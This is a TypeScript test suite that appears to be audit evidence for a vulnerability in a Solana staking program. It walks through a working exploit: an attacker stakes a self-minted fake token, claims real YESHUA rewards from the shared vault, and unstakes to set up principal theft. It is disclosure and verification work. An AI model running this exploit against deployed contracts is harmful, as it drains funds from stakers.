import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { YeshuaStakingProgram } from "../target/types/yeshua_staking_program";
import { expect } from "chai";
import {
  TOKEN_2022_PROGRAM_ID,
  ASSOCIATED_TOKEN_PROGRAM_ID,
  createMint,
  getAccount,
  getAssociatedTokenAddressSync,
  createAssociatedTokenAccountInstruction,
  mintTo,
} from "@solana/spl-token";
import { BN } from "bn.js";

// Evidence Title: F-2026-18255 — Unvalidated Mint Enables Unbacked Reward Claim (TS)
//
// Finding: F-2026-18255 — Unvalidated Mint In Stake Instruction Leads To
// Unbacked Rewards And Principal Theft
//
// This suite proves that `stake` accepts any Token-2022 mint instead of the
// mint recorded in `staking_config`. An attacker stakes worthless tokens and
// then claims real YESHUA rewards from the shared reward vault.
//
// Scope of this evidence: unbacked reward theft via fake-mint stake and
// claim_rewards. Principal theft (`unstake` -> cooldown -> `withdraw` against
// the legitimate staking vault) is specified in the finding Proof of Concept
// steps; a live validator cannot fast-forward the 7-day cooldown, so this TS
// evidence stops after unstake starts that cooldown.
describe("F-2026-18255: unvalidated stake mint enables unbacked reward claim", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);
  const connection = provider.connection;

  const program = anchor.workspace.yeshuaStakingProgram as Program<YeshuaStakingProgram>;

  const ONE_YESHUA = 1_000_000_000;

  let adminKeypair: anchor.web3.Keypair;
  let yeshuaMint: anchor.web3.PublicKey;
  let stakingVaultAddress: anchor.web3.PublicKey;
  let rewardVaultAddress: anchor.web3.PublicKey;
  let stakingConfigPda: anchor.web3.PublicKey;

  let attacker: anchor.web3.Keypair;
  let fakeMint: anchor.web3.PublicKey;
  let attackerFakeAta: anchor.web3.PublicKey;
  let attackerYeshuaAta: anchor.web3.PublicKey;
  let fakeVaultAddress: anchor.web3.PublicKey;

  async function getOrCreateATA(
    payer: anchor.web3.Keypair,
    mint: anchor.web3.PublicKey,
    owner: anchor.web3.PublicKey,
    allowOwnerOffCurve = false
  ): Promise<anchor.web3.PublicKey> {
    const ata = getAssociatedTokenAddressSync(
      mint,
      owner,
      allowOwnerOffCurve,
      TOKEN_2022_PROGRAM_ID
    );
    try {
      await getAccount(connection, ata, "confirmed", TOKEN_2022_PROGRAM_ID);
      return ata;
    } catch (e) {
      const tx = new anchor.web3.Transaction().add(
        createAssociatedTokenAccountInstruction(
          payer.publicKey,
          ata,
          owner,
          mint,
          TOKEN_2022_PROGRAM_ID,
          ASSOCIATED_TOKEN_PROGRAM_ID
        )
      );
      await anchor.web3.sendAndConfirmTransaction(connection, tx, [payer], {
        commitment: "confirmed",
        preflightCommitment: "confirmed",
      });
      return ata;
    }
  }

  async function airdrop(pubkey: anchor.web3.PublicKey, sol: number) {
    const sig = await connection.requestAirdrop(pubkey, sol * anchor.web3.LAMPORTS_PER_SOL);
    await connection.confirmTransaction(sig, "confirmed");
    const bal = await connection.getBalance(pubkey, "confirmed");
    if (bal < sol * anchor.web3.LAMPORTS_PER_SOL) {
      throw new Error(`Airdrop failed: expected >= ${sol} SOL, got ${bal} lamports`);
    }
  }

  async function balance(tokenAccount: anchor.web3.PublicKey): Promise<number> {
    try {
      return Number((await connection.getTokenAccountBalance(tokenAccount)).value.amount);
    } catch (e) {
      return 0;
    }
  }

  before(async () => {
    [stakingConfigPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("staking_config")],
      program.programId
    );
    [rewardVaultAddress] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("reward_vault")],
      program.programId
    );

    adminKeypair = (provider.wallet as anchor.Wallet).payer;

    const configAccountInfo = await connection.getAccountInfo(stakingConfigPda);
    if (configAccountInfo !== null) {
      const configState = await program.account.stakingConfig.fetch(stakingConfigPda);
      yeshuaMint = configState.yeshuaMint;
      stakingVaultAddress = configState.stakingVault;
      console.log("Reusing existing staking config.");
    } else {
      yeshuaMint = await createMint(
        connection,
        adminKeypair,
        adminKeypair.publicKey,
        null,
        9,
        undefined,
        undefined,
        TOKEN_2022_PROGRAM_ID
      );
      stakingVaultAddress = getAssociatedTokenAddressSync(
        yeshuaMint,
        stakingConfigPda,
        true,
        TOKEN_2022_PROGRAM_ID
      );

      await program.methods
        .initConfig()
        .accounts({
          admin: adminKeypair.publicKey,
          stakingConfig: stakingConfigPda,
          stakingVault: stakingVaultAddress,
          rewardVault: rewardVaultAddress,
          yeshuaMint: yeshuaMint,
          tokenProgram: TOKEN_2022_PROGRAM_ID,
          associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        })
        .signers([adminKeypair])
        .rpc();
      console.log("Initialized fresh staking config.");
    }

    // Fund the reward vault with real YESHUA so the attacker has something to steal.
    await mintTo(
      connection,
      adminKeypair,
      yeshuaMint,
      rewardVaultAddress,
      adminKeypair,
      1000 * ONE_YESHUA,
      [],
      undefined,
      TOKEN_2022_PROGRAM_ID
    );

    console.log(`\n========== F-2026-18255 PoC: Unvalidated Stake Mint (TS) ==========`);
    console.log(`  staking_config = ${stakingConfigPda.toBase58()}`);
    console.log(`  yeshua_mint    = ${yeshuaMint.toBase58()}`);
    console.log(`  staking_vault  = ${stakingVaultAddress.toBase58()}`);
    console.log(`  reward_vault   = ${rewardVaultAddress.toBase58()}`);
  });

  it("Step 1: Attacker mints a fraudulent Token-2022 and stakes it as if it were YESHUA", async () => {
    attacker = anchor.web3.Keypair.generate();
    await airdrop(attacker.publicKey, 2);

    // Attacker creates a worthless mint under their own authority and pays all fees.
    const fakeMintKp = anchor.web3.Keypair.generate();
    fakeMint = await createMint(
      connection,
      attacker,
      attacker.publicKey,
      null,
      9,
      fakeMintKp,
      { commitment: "confirmed" },
      TOKEN_2022_PROGRAM_ID
    );

    const mintAccount = await connection.getAccountInfo(fakeMint, "confirmed");
    if (!mintAccount || !mintAccount.owner.equals(TOKEN_2022_PROGRAM_ID)) {
      throw new Error(
        `fake mint is not a Token-2022 mint (owner=${mintAccount?.owner?.toBase58() ?? "missing"})`
      );
    }

    attackerFakeAta = await getOrCreateATA(attacker, fakeMint, attacker.publicKey);
    await mintTo(
      connection,
      attacker,
      fakeMint,
      attackerFakeAta,
      attacker,
      100 * ONE_YESHUA,
      [],
      { commitment: "confirmed" },
      TOKEN_2022_PROGRAM_ID
    );

    // The config-owned ATA for the FAKE mint. `stake` only checks the vault is
    // an ATA of (instruction mint, staking_config) — never against
    // staking_config.staking_vault — so this passes validation.
    fakeVaultAddress = await getOrCreateATA(attacker, fakeMint, stakingConfigPda, true);

    console.log(`\n----- ATTACK START -----`);
    console.log(`  attacker      = ${attacker.publicKey.toBase58()}`);
    console.log(`  fake_mint     = ${fakeMint.toBase58()}`);
    console.log(`  fake_vault    = ${fakeVaultAddress.toBase58()}`);

    const [userPositionCounterPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("user_position_counter"), attacker.publicKey.toBuffer()],
      program.programId
    );
    const [stakePositionPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [
        Buffer.from("stake_position"),
        attacker.publicKey.toBuffer(),
        new BN(0).toArrayLike(Buffer, "le", 4),
      ],
      program.programId
    );

    const realVaultBefore = await balance(stakingVaultAddress);

    const txStake = await program.methods
      .stake(new BN(100 * ONE_YESHUA), 1) // 100 fake tokens, Tier 1
      .accounts({
        investor: attacker.publicKey,
        investorTokenAccount: attackerFakeAta,
        stakingConfig: stakingConfigPda,
        stakingVault: fakeVaultAddress,
        userPositionCounter: userPositionCounterPda,
        stakePosition: stakePositionPda,
        yeshuaMint: fakeMint,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([attacker])
      .rpc();

    console.log(`[SUCCESS] stake() ACCEPTED the fraudulent mint. Signature: ${txStake}`);

    const position = await program.account.stakePosition.fetch(stakePositionPda);
    const fakeVaultBal = await balance(fakeVaultAddress);
    const realVaultAfter = await balance(stakingVaultAddress);

    console.log(`  position.amount     = ${position.amount.toString()} (fake units)`);
    console.log(`  fake vault balance  = ${fakeVaultBal} (worthless)`);
    console.log(`  real vault balance  = ${realVaultAfter} YESHUA (unchanged: no YESHUA deposited)`);

    // The program stored the full amount even though no YESHUA was deposited.
    expect(position.amount.toNumber()).to.equal(100 * ONE_YESHUA);
    expect(fakeVaultBal).to.equal(100 * ONE_YESHUA);
    // The real staking vault never received anything from the attacker.
    expect(realVaultAfter).to.equal(realVaultBefore);
  });

  it("Step 2: Attacker claims REAL YESHUA rewards for the fake-mint position", async () => {
    if (!fakeMint || !attacker) {
      throw new Error("Step 1 did not complete; cannot claim rewards for a missing fake position");
    }

    // Let rewards accrue for a few seconds.
    console.log("\nWaiting 3 seconds for rewards to accrue...");
    await new Promise((resolve) => setTimeout(resolve, 3100));

    // Attacker now supplies the LEGITIMATE mint and reward vault.
    attackerYeshuaAta = await getOrCreateATA(attacker, yeshuaMint, attacker.publicKey);

    const [userPositionCounterPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("user_position_counter"), attacker.publicKey.toBuffer()],
      program.programId
    );
    const [stakePositionPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [
        Buffer.from("stake_position"),
        attacker.publicKey.toBuffer(),
        new BN(0).toArrayLike(Buffer, "le", 4),
      ],
      program.programId
    );

    const attackerBefore = await balance(attackerYeshuaAta);
    const rewardVaultBefore = await balance(rewardVaultAddress);

    const txClaim = await program.methods
      .claimRewards()
      .accounts({
        investor: attacker.publicKey,
        investorTokenAccount: attackerYeshuaAta,
        stakingConfig: stakingConfigPda,
        rewardVault: rewardVaultAddress,
        userPositionCounter: userPositionCounterPda,
        stakePosition: stakePositionPda,
        yeshuaMint: yeshuaMint,
        tokenProgram: TOKEN_2022_PROGRAM_ID,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([attacker])
      .rpc();

    const attackerAfter = await balance(attackerYeshuaAta);
    const rewardVaultAfter = await balance(rewardVaultAddress);
    const stolen = attackerAfter - attackerBefore;

    console.log(`[SUCCESS] claim_rewards() paid REAL YESHUA. Signature: ${txClaim}`);
    console.log(`  attacker YESHUA before = ${attackerBefore}`);
    console.log(`  attacker YESHUA after  = ${attackerAfter}  (+${stolen})`);
    console.log(`  reward_vault drained   = ${rewardVaultBefore - rewardVaultAfter}`);
    console.log(`\n========== GAP CONFIRMED: fake stake -> real YESHUA rewards ==========\n`);

    // The attacker received real YESHUA despite never depositing any.
    expect(stolen).to.be.greaterThan(0);
    expect(rewardVaultBefore - rewardVaultAfter).to.equal(stolen);
  });

  it("Step 3: Attacker unstakes the fraudulent position (starts cooldown for principal theft)", async () => {
    if (!fakeMint || !attacker) {
      throw new Error("Step 1 did not complete; cannot unstake a missing fake position");
    }

    const [userPositionCounterPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [Buffer.from("user_position_counter"), attacker.publicKey.toBuffer()],
      program.programId
    );
    const [stakePositionPda] = anchor.web3.PublicKey.findProgramAddressSync(
      [
        Buffer.from("stake_position"),
        attacker.publicKey.toBuffer(),
        new BN(0).toArrayLike(Buffer, "le", 4),
      ],
      program.programId
    );

    const txUnstake = await program.methods
      .unstake()
      .accounts({
        investor: attacker.publicKey,
        stakingConfig: stakingConfigPda,
        userPositionCounter: userPositionCounterPda,
        stakePosition: stakePositionPda,
      })
      .signers([attacker])
      .rpc();

    const position = await program.account.stakePosition.fetch(stakePositionPda);
    console.log(`[SUCCESS] unstake() succeeded for the fraudulent position. Signature: ${txUnstake}`);
    console.log(`  position.isActive = ${position.isActive} (cooldown started)`);
    console.log(
      `  NOTE: withdraw() would transfer ${position.amount.toString()} REAL YESHUA principal ` +
        `from the shared vault after the 7-day cooldown. Principal drain is covered in the finding PoC steps; this evidence proves the unbacked reward path.`
    );

    expect(position.isActive).to.be.false;
  });
});
